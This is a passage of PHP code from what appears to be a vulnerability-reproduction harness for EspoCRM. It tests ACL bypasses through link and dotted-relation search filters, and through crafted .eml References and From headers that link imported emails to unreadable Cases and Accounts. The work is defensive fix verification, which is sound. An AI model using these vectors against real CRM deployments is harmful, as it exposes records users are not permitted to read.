                    Table::ACTION_DELETE => Table::LEVEL_NO,
                ],
            ],
            [
                Role::FIELD_FIELD_DATA => (object) [
                    Contact::ENTITY_TYPE => (object) [
                        'account' => (object) [
                            Table::ACTION_READ => Table::LEVEL_NO,
                            Table::ACTION_EDIT => Table::LEVEL_NO,
                        ],
                    ],
                ],
            ],
        );
        $userCId = $userC->getId();

        // User D: Contact read=all, Account read=all (no forbidden fields) for fix-strategy-agnostic
        // dotted-relation positive control (compatible with both SQL-join ACL fixes and Checker-level
        // `getLevel($foreignEntityType, ACTION_READ) !== LEVEL_ALL => Forbidden` fixes).
        $userD = reproCreateRegularUserWithRole($setupApp, $userDName, $password, [
            Contact::ENTITY_TYPE => [
                Table::ACTION_READ => Table::LEVEL_ALL,
                Table::ACTION_CREATE => Table::LEVEL_NO,
                Table::ACTION_EDIT => Table::LEVEL_NO,
                Table::ACTION_DELETE => Table::LEVEL_NO,
            ],
            Account::ENTITY_TYPE => [
                Table::ACTION_CREATE => Table::LEVEL_NO,
                Table::ACTION_READ => Table::LEVEL_ALL,
                Table::ACTION_EDIT => Table::LEVEL_NO,
                Table::ACTION_DELETE => Table::LEVEL_NO,
            ],
        ]);
        $userDId = $userD->getId();

        $secretAccount = $em->createEntity(Account::ENTITY_TYPE, [
            'name' => 'Secret Acct 45',
            'description' => 'SECRET-MARKER-45',
            'assignedUserId' => $adminId,
        ], [SaveOption::CREATED_BY_ID => $adminId]);
        $secretAccountId = $secretAccount->getId();

        $ownAccount = $em->createEntity(Account::ENTITY_TYPE, [
            'name' => 'Own Acct 45',
            'description' => 'OWN-MARKER-45',
            'assignedUserId' => $userBId,
        ], [SaveOption::CREATED_BY_ID => $userBId]);
        $ownAccountId = $ownAccount->getId();

        $contactOnSecret = $em->createEntity(Contact::ENTITY_TYPE, [
            'firstName' => 'Bug45',
            'lastName' => 'SecretContact',
            'accountId' => $secretAccountId,
            'accountsIds' => [$secretAccountId],
            'assignedUserId' => $adminId,
        ], [SaveOption::CREATED_BY_ID => $adminId]);
        $contactOnSecretId = $contactOnSecret->getId();

        $contactOnOwn = $em->createEntity(Contact::ENTITY_TYPE, [
            'firstName' => 'Bug45',
            'lastName' => 'OwnContact',
            'accountId' => $ownAccountId,
            'accountsIds' => [$ownAccountId],
            'assignedUserId' => $userBId,
        ], [SaveOption::CREATED_BY_ID => $userBId]);
        $contactOnOwnId = $contactOnOwn->getId();

        $contactUnlinked = $em->createEntity(Contact::ENTITY_TYPE, [
            'firstName' => 'Bug45',
            'lastName' => 'UnlinkedContact',
            'accountId' => null,
            'accountsIds' => [],
            'assignedUserId' => $adminId,
        ], [SaveOption::CREATED_BY_ID => $adminId]);
        $contactUnlinkedId = $contactUnlinked->getId();

        $userAApp = reproBootAuthenticatedApp($applicationParams, $userAName, $password);
        $userBApp = reproBootAuthenticatedApp($applicationParams, $userBName, $password);
        $userCApp = reproBootAuthenticatedApp($applicationParams, $userCName, $password);
        $userDApp = reproBootAuthenticatedApp($applicationParams, $userDName, $password);

        /** @var Acl $userAAcl */
        $userAAcl = $userAApp->getContainer()->getByClass(Acl::class);
        /** @var Acl $userBAcl */
        $userBAcl = $userBApp->getContainer()->getByClass(Acl::class);
        /** @var Acl $userCAcl */
        $userCAcl = $userCApp->getContainer()->getByClass(Acl::class);
        /** @var Acl $userDAcl */
        $userDAcl = $userDApp->getContainer()->getByClass(Acl::class);

        $aclSanityOk = !$userAAcl->checkEntityRead($secretAccount)
            && !$userBAcl->checkEntityRead($secretAccount)
            && $userBAcl->checkEntityRead($ownAccount)
            && $userAAcl->checkEntityRead($contactOnSecret)
            && $userAAcl->checkEntityRead($contactUnlinked)
            && $userBAcl->checkEntityRead($contactOnOwn)
            && $userCAcl->checkEntityRead($contactOnSecret)
            && $userDAcl->checkEntityRead($ownAccount)
            && $userDAcl->checkEntityRead($contactOnOwn)
            && in_array('account', $userCAcl->getScopeForbiddenFieldList(Contact::ENTITY_TYPE), true);

        /**
         * Exercises the real HTTP GET /Contact Record\Service::find() path (withStrictAccessControl).
         *
         * @param array<string, mixed> $rawWhere
         * @return array{
         *   blocked: bool,
         *   forbidden: bool,
         *   forbiddenViaPrevious: bool,
         *   badRequest: bool,
         *   ids: list<string>,
         *   matchedSecret: bool,
         *   matchedOwn: bool,
         *   matchedUnlinked: bool
         * }
         */
        $runRecordServiceLinkWhere = static function (
            Application $app,
            array $rawWhere,
            bool $allowPlainBadRequest = false,
        ) use ($contactOnSecretId, $contactOnOwnId, $contactUnlinkedId): array {
            /** @var ServiceContainer $svcContainer */
            $svcContainer = $app->getContainer()->get('recordServiceContainer');
            $contactSvc = $svcContainer->get(Contact::ENTITY_TYPE);

            $searchParams = SearchParams::create()->withWhere(WhereItem::fromRaw($rawWhere));

            $forbidden = false;
            $forbiddenViaPrevious = false;
            $badRequest = false;
            $ids = [];
            try {
                $collection = $contactSvc->find($searchParams)->getCollection();
                foreach ($collection as $item) {
                    $ids[] = $item->getId();
                }
            } catch (Forbidden) {
                $forbidden = true;
            } catch (BadRequest $e) {
                // Record\Service::find() wraps Checker::checkLink()'s Forbidden into
                // BadRequest($e->getMessage(), 400, $e); inspect the full exception chain so
                // a fixed Checker::checkLink() is cleanly distinguished from a plain BadRequest.
                // Rethrow unexpected non-Forbidden BadRequest on valid link filters so broken fixes
                // surface as ERROR instead of false-passing as blocked.
                $badRequest = true;
                if (reproExceptionChainHasForbidden($e)) {
                    $forbidden = true;
                    $forbiddenViaPrevious = true;
                }
                if (!$forbidden && !$allowPlainBadRequest) {
                    throw $e;
                }
            }

            return [
                'blocked' => $forbidden,
                'forbidden' => $forbidden,
                'forbiddenViaPrevious' => $forbiddenViaPrevious,
                'badRequest' => $badRequest,
                'ids' => $ids,
                'matchedSecret' => in_array($contactOnSecretId, $ids, true),
                'matchedOwn' => in_array($contactOnOwnId, $ids, true),
                'matchedUnlinked' => in_array($contactUnlinkedId, $ids, true),
            ];
        };

        /**
         * Exercises SelectBuilder::withAccessControlFilter()->withWherePermissionCheck()
         * for dotted relation predicates (Checker::checkAttributePermissionWithLink).
         *
         * @return array{blocked: bool, ids: list<string>, matchedSecret: bool, matchedOwn: bool, matchedUnlinked: bool}
         */
        $runDottedSelectBuilder = static function (
            Application $app,
            string $attribute,
            string $value,
        ) use ($contactOnSecretId, $contactOnOwnId, $contactUnlinkedId): array {
            /** @var SelectBuilderFactory $sbf */
            $sbf = $app->getInjectableFactory()->create(SelectBuilderFactory::class);
            /** @var EntityManager $appEm */
            $appEm = $app->getContainer()->getByClass(EntityManager::class);

            $searchParams = SearchParams::create()->withWhere(
                WhereItem::fromRaw([
                    'type' => 'equals',
                    'attribute' => $attribute,
                    'value' => $value,
                ])
            );

            $blocked = false;
            $ids = [];
            try {
                $query = $sbf->create()
                    ->from(Contact::ENTITY_TYPE)
                    ->withAccessControlFilter()
                    ->withWherePermissionCheck()
                    ->withSearchParams($searchParams)
                    ->build();

                foreach ($appEm->getRDBRepositoryByClass(Contact::class)->clone($query)->find() as $item) {
                    $ids[] = $item->getId();
                }
            } catch (Forbidden) {
                $blocked = true;
            } catch (BadRequest $e) {
                if (!reproExceptionChainHasForbidden($e)) {
                    throw $e;
                }
                $blocked = true;
            }

            return [
                'blocked' => $blocked,
                'ids' => $ids,
                'matchedSecret' => in_array($contactOnSecretId, $ids, true),
                'matchedOwn' => in_array($contactOnOwnId, $ids, true),
                'matchedUnlinked' => in_array($contactUnlinkedId, $ids, true),
            ];
        };

        // Positive controls:
        // - User B (Account read=own): linkedWith on User B's OWN Account MUST return $contactOnOwn.
        // - User D (Contact read=all, Account read=all):
        //   1. dotted filter on account.name MUST return $contactOnOwn;
        //   2. isLinked (IS_LINKED_WITH_ANY) MUST return both linked contacts and exclude $contactUnlinked;
        //   3. isNotLinked (IS_LINKED_WITH_NONE) MUST return $contactUnlinked and exclude linked contacts.
        //   All three stay green under both SQL-join foreign-ACL fixes and Checker-level `read !== LEVEL_ALL => Forbidden`,
        //   while catching over-broad fixes that blindly reject isLinked/isNotLinked for every user.
        $posCtrlLinked = $runRecordServiceLinkWhere($userBApp, [
            'type' => WhereItemType::IS_LINKED_WITH,
            'attribute' => 'accounts',
            'value' => [$ownAccountId],
        ]);
        $posCtrlDotted = $runDottedSelectBuilder($userDApp, 'account.name', 'Own Acct 45');
        $posCtrlDottedDesc = $runDottedSelectBuilder($userDApp, 'account.description', 'OWN-MARKER-45');
        $posCtrlIsLinked = $runRecordServiceLinkWhere($userDApp, [
            'type' => WhereItemType::IS_LINKED_WITH_ANY,
            'attribute' => 'accounts',
        ]);
        $posCtrlIsNotLinked = $runRecordServiceLinkWhere($userDApp, [
            'type' => WhereItemType::IS_LINKED_WITH_NONE,
            'attribute' => 'accounts',
        ]);
        $posCtrlOk = !$posCtrlLinked['blocked']
            && $posCtrlLinked['matchedOwn']
            && !$posCtrlLinked['matchedSecret']
            && !$posCtrlLinked['matchedUnlinked']
            && !$posCtrlDotted['blocked']
            && $posCtrlDotted['matchedOwn']
            && !$posCtrlDotted['matchedSecret']
            && !$posCtrlDotted['matchedUnlinked']
            && !$posCtrlDottedDesc['blocked']
            && $posCtrlDottedDesc['matchedOwn']
            && !$posCtrlDottedDesc['matchedSecret']
            && !$posCtrlDottedDesc['matchedUnlinked']
            && !$posCtrlIsLinked['blocked']
            && $posCtrlIsLinked['matchedOwn']
            && $posCtrlIsLinked['matchedSecret']
            && !$posCtrlIsLinked['matchedUnlinked']
            && !$posCtrlIsNotLinked['blocked']
            && $posCtrlIsNotLinked['matchedUnlinked']
            && !$posCtrlIsNotLinked['matchedOwn']
            && !$posCtrlIsNotLinked['matchedSecret'];

        // Vector A1 (real Record\Service::find() across all three early-return Checker::checkLink() paths
        // under Account create=yes, read=no — Checker.php:333 omits Table::ACTION_READ):
        // - A1a: isLinked (WhereItemType::IS_LINKED_WITH_ANY) leaks $contactOnSecret while excluding $contactUnlinked.
        // - A1b: isNotLinked (WhereItemType::IS_LINKED_WITH_NONE) returns $contactUnlinked while excluding $contactOnSecret.
        // - A1c: linkedWith with value=null bypasses Checker::checkLink() without throwing Forbidden (falls through to Converter BadRequest).
        $vecA1a = $runRecordServiceLinkWhere($userAApp, [
            'type' => WhereItemType::IS_LINKED_WITH_ANY,
            'attribute' => 'accounts',
        ]);
        $a1aLeaked = !$vecA1a['blocked'] && $vecA1a['matchedSecret'];

        $vecA1b = $runRecordServiceLinkWhere($userAApp, [
            'type' => WhereItemType::IS_LINKED_WITH_NONE,
            'attribute' => 'accounts',
        ]);
        $a1bLeaked = !$vecA1b['blocked'] && $vecA1b['matchedUnlinked'] && !$vecA1b['matchedSecret'];

        $vecA1c = $runRecordServiceLinkWhere($userAApp, [
            'type' => WhereItemType::IS_LINKED_WITH,
            'attribute' => 'accounts',
            'value' => null,
        ], allowPlainBadRequest: true);
        $a1cLeaked = !$vecA1c['forbidden'];

        $vecA1Leaked = $a1aLeaked || $a1bLeaked || $a1cLeaked;

        // Vector B0 (real HTTP GET /Contact Record\Service::find() under Account read=own):
        // - B0a: isLinked (IS_LINKED_WITH_ANY) leaks $contactOnSecret (linked ONLY to admin's unreadable
        //   $secretAccount), acting as a link-membership oracle over unreadable Accounts.
        // - B0b: isNotLinked (IS_LINKED_WITH_NONE) excludes $contactOnSecret while returning $contactUnlinked.
        //   Under either a Checker Forbidden fix or a SQL foreign-ACL join fix, neither vector leaks membership.
        $vecB0a = $runRecordServiceLinkWhere($userBApp, [
            'type' => WhereItemType::IS_LINKED_WITH_ANY,
            'attribute' => 'accounts',
        ]);
        $b0aLeaked = !$vecB0a['blocked'] && $vecB0a['matchedSecret'];

        $vecB0b = $runRecordServiceLinkWhere($userBApp, [
            'type' => WhereItemType::IS_LINKED_WITH_NONE,
            'attribute' => 'accounts',
        ]);
        $b0bLeaked = !$vecB0b['blocked'] && !$vecB0b['matchedSecret'] && $vecB0b['matchedUnlinked'];

        $vecB0Leaked = $b0aLeaked || $b0bLeaked;

        // Programmatic SelectBuilder::withAccessControlFilter()->withWherePermissionCheck() dotted-relation vectors
        // (core HTTP Record\Service::find() enables withComplexExpressionsForbidden(); these guard internal
        // SelectBuilder/Checker::checkAttributePermissionWithLink() callers that permit dotted predicates):
        // - Vector A2: dotted account.description under Account create=yes, read=no (Checker:281).
        $vecA2 = $runDottedSelectBuilder($userAApp, 'account.description', 'SECRET-MARKER-45');
        $vecA2Leaked = !$vecA2['blocked'] && $vecA2['matchedSecret'];

        // - Vector B1: dotted account.name under Account read=own (no foreign record-level ACL).
        $vecB1 = $runDottedSelectBuilder($userBApp, 'account.name', 'Secret Acct 45');
        $vecB1Leaked = !$vecB1['blocked'] && $vecB1['matchedSecret'];

        // - Vector B2: dotted account.name under Contact.account field read=no (Checker:282 omits getScopeForbiddenFieldList).
        $vecB2 = $runDottedSelectBuilder($userCApp, 'account.name', 'Secret Acct 45');
        $vecB2Leaked = !$vecB2['blocked'] && $vecB2['matchedSecret'];

        // - Vector B3: isolated field-level guard on OWN readable Account (Account.description read=no on OWN-MARKER-45).
        $vecB3 = $runDottedSelectBuilder($userBApp, 'account.description', 'OWN-MARKER-45');
        $vecB3Leaked = !$vecB3['blocked'] && $vecB3['matchedOwn'];
    } finally {
        reproRunCleanupSteps(
            static function () use ($em, $contactOnSecretId, $contactOnOwnId, $contactUnlinkedId): void {
                foreach ([$contactOnSecretId, $contactOnOwnId, $contactUnlinkedId] as $cid) {
                    if ($cid === null) {
                        continue;
                    }
                    $c = $em->getEntityById(Contact::ENTITY_TYPE, $cid);
                    if ($c !== null) {
                        $em->removeEntity($c);
                    }
                }
            },
            static function () use ($em, $secretAccountId, $ownAccountId): void {
                foreach ([$secretAccountId, $ownAccountId] as $aid) {
                    if ($aid === null) {
                        continue;
                    }
                    $a = $em->getEntityById(Account::ENTITY_TYPE, $aid);
                    if ($a !== null) {
                        $em->removeEntity($a);
                    }
                }
            },
            static function () use ($em, $userAId, $userBId, $userCId, $userDId): void {
                foreach ([$userAId, $userBId, $userCId, $userDId] as $uid) {
                    if ($uid === null) {
                        continue;
                    }
                    $u = $em->getEntityById(User::ENTITY_TYPE, $uid);
                    if ($u !== null) {
                        $em->removeEntity($u);
                    }
                }
            },
            static function () use ($em, $userAName, $userBName, $userCName, $userDName): void {
                foreach ([$userAName . '_role', $userBName . '_role', $userCName . '_role', $userDName . '_role'] as $roleName) {
                    $role = $em->getRDBRepositoryByClass(Role::class)
                        ->where(['name' => $roleName])
                        ->findOne();
                    if ($role !== null) {
                        $em->removeEntity($role);
                    }
                }
            },
        );
    }

    if (!$aclSanityOk || !$posCtrlOk) {
        $status = 'ERROR';
    } elseif ($vecA1Leaked || $vecB0Leaked || $vecA2Leaked || $vecB1Leaked || $vecB2Leaked || $vecB3Leaked) {
        $status = 'REPRODUCED';
    } else {
        $status = 'FIXED';
    }

    return [
        'bugId' => BUG_45_ID,
        'status' => $status,
        'expected' => 'User B linkedWith on own Account and User D (Account read=all) dotted + isLinked + isNotLinked filters return exact expected contacts (positive controls); '
            . 'HTTP Record\Service::find vectors A1 (isLinked/isNotLinked/linkedWith-null under Account read=no, create=yes) '
            . 'and B0 (isLinked/isNotLinked under Account read=own leaking unreadable $secretAccount membership), plus '
            . 'programmatic SelectBuilder dotted vectors A2 (account.description under Account read=no, create=yes), '
            . 'B1 (account.name under Account read=own), B2 (account.name under Contact.account field read=no), and '
            . 'B3 (account.description on own Account under Account.description read=no) must ALL be blocked without '
            . 'leaking target contacts or link membership.',
        'actual' => sprintf(
            'aclSanity=%s, posCtrlOwn=%s; A1_httpReadNo[leaked=%s(isLinked=%s, isNotLinked=%s, linkedWithNull=%s)]; '
            . 'B0_httpReadOwn[leaked=%s(isLinked=%s, isNotLinked=%s)]; '
            . 'SelectBuilder(A2_dottedReadNo[blocked=%s, leaked=%s]; B1_readOwnOracle[blocked=%s, leaked=%s]; '
            . 'B2_forbiddenLinkField[blocked=%s, leaked=%s]; B3_ownDescReadNo[blocked=%s, leaked=%s]).',
            $aclSanityOk ? 'YES' : 'NO',
            $posCtrlOk ? 'YES' : 'NO',
            $vecA1Leaked ? 'YES' : 'NO',
            $a1aLeaked ? 'YES' : 'NO',
            $a1bLeaked ? 'YES' : 'NO',
            $a1cLeaked ? 'YES' : 'NO',
            $vecB0Leaked ? 'YES' : 'NO',
            $b0aLeaked ? 'YES' : 'NO',
            $b0bLeaked ? 'YES' : 'NO',
            $vecA2['blocked'] ? 'YES' : 'NO',
            $vecA2Leaked ? 'YES' : 'NO',
            $vecB1['blocked'] ? 'YES' : 'NO',
            $vecB1Leaked ? 'YES' : 'NO',
            $vecB2['blocked'] ? 'YES' : 'NO',
            $vecB2Leaked ? 'YES' : 'NO',
            $vecB3['blocked'] ? 'YES' : 'NO',
            $vecB3Leaked ? 'YES' : 'NO',
        ),
        'evidence' => [
            'aclSanityOk' => $aclSanityOk,
            'posCtrlLinked' => $posCtrlLinked,
            'posCtrlDotted' => $posCtrlDotted,
            'posCtrlOk' => $posCtrlOk,
            'vecA1a' => $vecA1a,
            'a1aLeaked' => $a1aLeaked,
            'vecA1b' => $vecA1b,
            'a1bLeaked' => $a1bLeaked,
            'vecA1c' => $vecA1c,
            'a1cLeaked' => $a1cLeaked,
            'vecA1Leaked' => $vecA1Leaked,
            'vecB0a' => $vecB0a,
            'b0aLeaked' => $b0aLeaked,
            'vecB0b' => $vecB0b,
            'b0bLeaked' => $b0bLeaked,
            'vecB0Leaked' => $vecB0Leaked,
            'vecA2' => $vecA2,
            'vecA2Leaked' => $vecA2Leaked,
            'vecB1' => $vecB1,
            'vecB1Leaked' => $vecB1Leaked,
            'vecB2' => $vecB2,
            'vecB2Leaked' => $vecB2Leaked,
            'vecB3' => $vecB3,
            'vecB3Leaked' => $vecB3Leaked,
        ],
        'sourceFile' => $sourceFile,
    ];
}

/**
 * BUG-46:
 *   `PostImportEml::process()` (`POST /api/v1/Email/action/importEml`) -> `ImportEmlService::import()`
 *   invokes `DefaultImporter::import()` + `DefaultParentFinder::find()` without enforcing user-scoped
 *   ACL on resolved parent records (nor on derived `email.account_id` via `Email::fillAccount()`):
 *   - Vector 1: An imported `.eml` carrying a crafted `References: <Case/<secretCaseId>/...@espo>` header
 *     (and `[#<caseNumber>]` subject) silently links the imported `Email` to an admin-only `Case` (and its
 *     unreadable `Account`) that the caller cannot read (`Case read=own`, `Account read=no`), then exposes
 *     `parentId`/`parentName` and `accountId`/`accountName` via `Email Record\Service::read()`.
 *   - Vector 2: An imported `.eml` carrying a `From:` address matching an unreadable `Account` (`Account
 *     read=no`) silently links the imported `Email` to that `Account` via `DefaultParentFinder::getByFromAddress()`
 *     and populates/exposes both `parentId`/`parentName` and `accountId`/`accountName`.
 *
 * @return array<string, mixed>
 */
function runBug46ImportEmlSecretParentAndAclBypass(
    Application $setupApp,
    ApplicationParams $applicationParams,
    string $adminUser,
): array {
    $sourceFile = BUG_SOURCE_FILES[BUG_46_ID];
    $password = 'Bug46Pass123!';
    $lowUserName = 'repro_bug46_low_user';
    $acctOwnUserName = 'repro_bug46_acct_own_user';
    $runToken = bin2hex(random_bytes(6));

    /** @var EntityManager $em */
    $em = $setupApp->getContainer()->getByClass(EntityManager::class);
    /** @var FileStorageManager $fileStorage */
    $fileStorage = $setupApp->getContainer()->get('fileStorageManager');

    $adminEntity = $em->getRDBRepositoryByClass(User::class)
        ->where([User::FIELD_USER_NAME => $adminUser])
        ->findOne();
    if ($adminEntity === null) {
        throw new RuntimeException("BUG-46 setup failed: admin user '{$adminUser}' not found.");
    }
    $adminId = $adminEntity->getId();

    $lowUserId = null;
    $acctOwnUserId = null;
    $secretCaseId = null;
    $ownCaseId = null;
    $secretAccountId = null;
    $ownAccountId = null;
    /** @var list<string> $createdEmailIds */
    $createdEmailIds = [];
    /** @var list<string> $createdAttachmentIds */
    $createdAttachmentIds = [];

    try {
        $lowUser = reproCreateRegularUserWithRole($setupApp, $lowUserName, $password, [
            Email::ENTITY_TYPE => [
                Table::ACTION_CREATE => Table::LEVEL_YES,
                Table::ACTION_READ => Table::LEVEL_OWN,
                Table::ACTION_EDIT => Table::LEVEL_OWN,
                Table::ACTION_DELETE => Table::LEVEL_OWN,
            ],
            'Import' => true,
            CaseObj::ENTITY_TYPE => [
                Table::ACTION_READ => Table::LEVEL_OWN,
                Table::ACTION_CREATE => Table::LEVEL_NO,
                Table::ACTION_EDIT => Table::LEVEL_NO,
                Table::ACTION_DELETE => Table::LEVEL_NO,
            ],
            Account::ENTITY_TYPE => [
                Table::ACTION_READ => Table::LEVEL_NO,
                Table::ACTION_CREATE => Table::LEVEL_NO,
                Table::ACTION_EDIT => Table::LEVEL_NO,
                Table::ACTION_DELETE => Table::LEVEL_NO,
            ],
        ]);
        $lowUserId = $lowUser->getId();

        // Dedicated Account read=own user for positive control verifying legitimate From:-address
        // resolution (DefaultParentFinder::getByFromAddress + Email::fillAccount) stays intact.
        $acctOwnUser = reproCreateRegularUserWithRole($setupApp, $acctOwnUserName, $password, [
            Email::ENTITY_TYPE => [
                Table::ACTION_CREATE => Table::LEVEL_YES,
                Table::ACTION_READ => Table::LEVEL_OWN,
                Table::ACTION_EDIT => Table::LEVEL_OWN,
                Table::ACTION_DELETE => Table::LEVEL_OWN,
            ],
            'Import' => true,
            Account::ENTITY_TYPE => [
                Table::ACTION_READ => Table::LEVEL_OWN,
                Table::ACTION_CREATE => Table::LEVEL_NO,
                Table::ACTION_EDIT => Table::LEVEL_NO,
                Table::ACTION_DELETE => Table::LEVEL_NO,
            ],
        ]);
        $acctOwnUserId = $acctOwnUser->getId();

        $secretAcctEmail = "bug46-secret-acct-{$runToken}@example.test";
        $secretAccount = $em->createEntity(Account::ENTITY_TYPE, [
            'name' => 'Secret Board Account 46',
            'emailAddress' => $secretAcctEmail,
            'assignedUserId' => $adminId,
        ], [SaveOption::CREATED_BY_ID => $adminId]);
        $secretAccountId = $secretAccount->getId();

        $ownAcctEmail = "bug46-own-acct-{$runToken}@example.test";
        $ownAccount = $em->createEntity(Account::ENTITY_TYPE, [
            'name' => 'Own Allowed Account 46',
            'emailAddress' => $ownAcctEmail,
            'assignedUserId' => $acctOwnUserId,
        ], [SaveOption::CREATED_BY_ID => $acctOwnUserId]);
        $ownAccountId = $ownAccount->getId();

        $secretCase = $em->createEntity(CaseObj::ENTITY_TYPE, [
            'name' => 'Secret Board Case 46',
            'accountId' => $secretAccountId,
            'assignedUserId' => $adminId,
        ], [SaveOption::CREATED_BY_ID => $adminId]);
        $secretCaseId = $secretCase->getId();
        $secretCaseNumber = (string) ($secretCase->get('number') ?? '4601');

        $ownCase = $em->createEntity(CaseObj::ENTITY_TYPE, [
            'name' => 'Own Allowed Case 46',
            'assignedUserId' => $lowUserId,
        ], [SaveOption::CREATED_BY_ID => $lowUserId]);
        $ownCaseId = $ownCase->getId();
        $ownCaseNumber = (string) ($ownCase->get('number') ?? '4602');

        $lowApp = reproBootAuthenticatedApp($applicationParams, $lowUserName, $password);
        /** @var Acl $lowAcl */
        $lowAcl = $lowApp->getContainer()->getByClass(Acl::class);

        $acctOwnApp = reproBootAuthenticatedApp($applicationParams, $acctOwnUserName, $password);
        /** @var Acl $acctOwnAcl */
        $acctOwnAcl = $acctOwnApp->getContainer()->getByClass(Acl::class);

        $aclSanityOk = !$lowAcl->checkEntityRead($secretCase)
            && $lowAcl->checkEntityRead($ownCase)
            && !$lowAcl->checkEntityRead($secretAccount)
            && $lowAcl->checkScope('Import')
            && $lowAcl->checkScope(Email::ENTITY_TYPE, Table::ACTION_CREATE)
            && $acctOwnAcl->checkEntityRead($ownAccount)
            && !$acctOwnAcl->checkEntityRead($secretAccount)
            && $acctOwnAcl->checkScope('Import');

        /** @var ServiceContainer $lowServices */
        $lowServices = $lowApp->getContainer()->get('recordServiceContainer');
        $lowEmailSvc = $lowServices->get(Email::ENTITY_TYPE);

        /** @var ServiceContainer $acctOwnServices */
        $acctOwnServices = $acctOwnApp->getContainer()->get('recordServiceContainer');
        $acctOwnEmailSvc = $acctOwnServices->get(Email::ENTITY_TYPE);

        /**
         * Invoke the real HTTP POST /api/v1/Email/action/importEml action (PostImportEml::process).
         *
         * @return array{statusCode: int, emailId: ?string, raw: string}
         */
        $invokePostImportEmlForApp = static function (Application $targetApp, string $fileId): array {
            $psrReq = (new ServerRequestFactory())
                ->createServerRequest('POST', '/api/v1/Email/action/importEml')
                ->withHeader('Content-Type', 'application/json');
            $psrReq->getBody()->write(json_encode(['fileId' => $fileId], JSON_THROW_ON_ERROR));
            $psrReq->getBody()->rewind();
            $req = new RequestWrapper($psrReq);

            /** @var PostImportEml $action */
            $action = $targetApp->getInjectableFactory()->create(PostImportEml::class);
            $resp = $action->process($req);

            $bodyStream = $resp->getBody();
            $bodyStream->rewind();
            $raw = $bodyStream->getContents();
            $decoded = json_decode($raw, true);
            $emailId = (is_array($decoded) && isset($decoded['id']) && is_string($decoded['id']) && $decoded['id'] !== '')
                ? $decoded['id']
                : null;

            return [
                'statusCode' => $resp->getStatusCode(),
                'emailId' => $emailId,
                'raw' => $raw,
            ];
        };

        $invokePostImportEml = static function (string $fileId) use ($invokePostImportEmlForApp, $lowApp): array {
            return $invokePostImportEmlForApp($lowApp, $fileId);
        };

        $createEmlAttachment = static function (
            string $fileName,
            string $rawEml,
            ?string $ownerUserId = null,
        ) use ($em, $lowUserId, &$createdAttachmentIds): Attachment {
            /** @var Attachment $att */
            $att = $em->createEntity(Attachment::ENTITY_TYPE, [
                'name' => $fileName,
                'type' => 'message/rfc822',
                'role' => Attachment::ROLE_ATTACHMENT,
                'relatedType' => 'ImportEml',
                'field' => 'file',
                'contents' => $rawEml,
            ], [SaveOption::CREATED_BY_ID => $ownerUserId ?? $lowUserId]);
            $createdAttachmentIds[] = $att->getId();

            return $att;
        };

        // Positive control 1 (References): import a valid RFC822 .eml referencing $lowUser's own readable Case via PostImportEml.
        $ownEml = "From: bug46-own-sender-{$runToken}@example.test\r\n"
            . "To: bug46-own-rcpt-{$runToken}@example.test\r\n"
            . "Message-ID: <bug46-own-{$runToken}@example.test>\r\n"
            . "References: <Case/{$ownCaseId}/1700000000/1@espo>\r\n"
            . "Subject: Re: [#{$ownCaseNumber}] Allowed EML 46\r\n"
            . "Date: Mon, 01 Jan 2024 12:00:00 +0000\r\n"
            . "MIME-Version: 1.0\r\n"
            . "Content-Type: text/plain; charset=UTF-8\r\n"
            . "\r\n"
            . "Allowed positive-control EML body 46.\r\n";
        $ownAtt = $createEmlAttachment("bug46-own-{$runToken}.eml", $ownEml);

        // Positive control 2 (From-address): import a From:-only .eml (no References header) matching
        // $acctOwnUser's own readable Account so blanket-disabling getByFromAddress()/fillAccount() fails as ERROR.
        $ownFromEml = "From: {$ownAcctEmail}\r\n"
            . "To: bug46-own-from-rcpt-{$runToken}@example.test\r\n"
            . "Message-ID: <bug46-own-from-{$runToken}@example.test>\r\n"
            . "Subject: Allowed From-Address EML 46\r\n"
            . "Date: Mon, 01 Jan 2024 12:00:00 +0000\r\n"
            . "MIME-Version: 1.0\r\n"
            . "Content-Type: text/plain; charset=UTF-8\r\n"
            . "\r\n"
            . "Allowed positive-control From-only EML body 46.\r\n";
        $ownFromAtt = $createEmlAttachment("bug46-own-from-{$runToken}.eml", $ownFromEml, $acctOwnUserId);

        $posCtrlOk = false;
        $posCtrlError = null;
        $posCtrlParentType = null;
        $posCtrlParentId = null;
        try {
            $ownResp = $invokePostImportEml($ownAtt->getId());
            if ($ownResp['statusCode'] !== 200 || $ownResp['emailId'] === null) {
                $posCtrlError = sprintf(
                    'Unexpected PostImportEml response: status=%d, body=%s',
                    $ownResp['statusCode'],
                    $ownResp['raw'],
                );
            } else {
                $ownEmailId = $ownResp['emailId'];
                $createdEmailIds[] = $ownEmailId;
                $ownRead = $lowEmailSvc->read($ownEmailId, ReadParams::create())->getEntity();
                $posCtrlParentType = is_string($ownRead->get('parentType')) ? $ownRead->get('parentType') : null;
                $posCtrlParentId = is_string($ownRead->get('parentId')) ? $ownRead->get('parentId') : null;
                // Must preserve legitimate parent-linking to $lowUser's own readable Case so an
                // over-broad fix that disables EML parent resolution altogether fails as ERROR, not FIXED.
                $posCtrlRefOk = $ownRead->getId() === $ownEmailId
                    && $posCtrlParentType === CaseObj::ENTITY_TYPE
                    && $posCtrlParentId === $ownCaseId;
                if (!$posCtrlRefOk) {
                    $posCtrlError = sprintf(
                        'Own-Case parent link not preserved (got parentType=%s, parentId=%s; expected Case/%s)',
                        $posCtrlParentType ?? 'null',
                        $posCtrlParentId ?? 'null',
                        $ownCaseId,
                    );
                } else {
                    $ownFromResp = $invokePostImportEmlForApp($acctOwnApp, $ownFromAtt->getId());
                    if ($ownFromResp['statusCode'] !== 200 || $ownFromResp['emailId'] === null) {
                        $posCtrlError = sprintf(
                            'Unexpected From-only PostImportEml response: status=%d, body=%s',
                            $ownFromResp['statusCode'],
                            $ownFromResp['raw'],
                        );
                    } else {
                        $ownFromEmailId = $ownFromResp['emailId'];
                        $createdEmailIds[] = $ownFromEmailId;
                        $ownFromRead = $acctOwnEmailSvc->read($ownFromEmailId, ReadParams::create())->getEntity();
                        $fromParentType = is_string($ownFromRead->get('parentType')) ? $ownFromRead->get('parentType') : null;
                        $fromParentId = is_string($ownFromRead->get('parentId')) ? $ownFromRead->get('parentId') : null;
                        $fromAccountId = is_string($ownFromRead->get('accountId')) ? $ownFromRead->get('accountId') : null;
                        $posCtrlOk = $ownFromRead->getId() === $ownFromEmailId
                            && $fromParentType === Account::ENTITY_TYPE
                            && $fromParentId === $ownAccountId
                            && $fromAccountId === $ownAccountId;
                        if (!$posCtrlOk) {
                            $posCtrlError = sprintf(
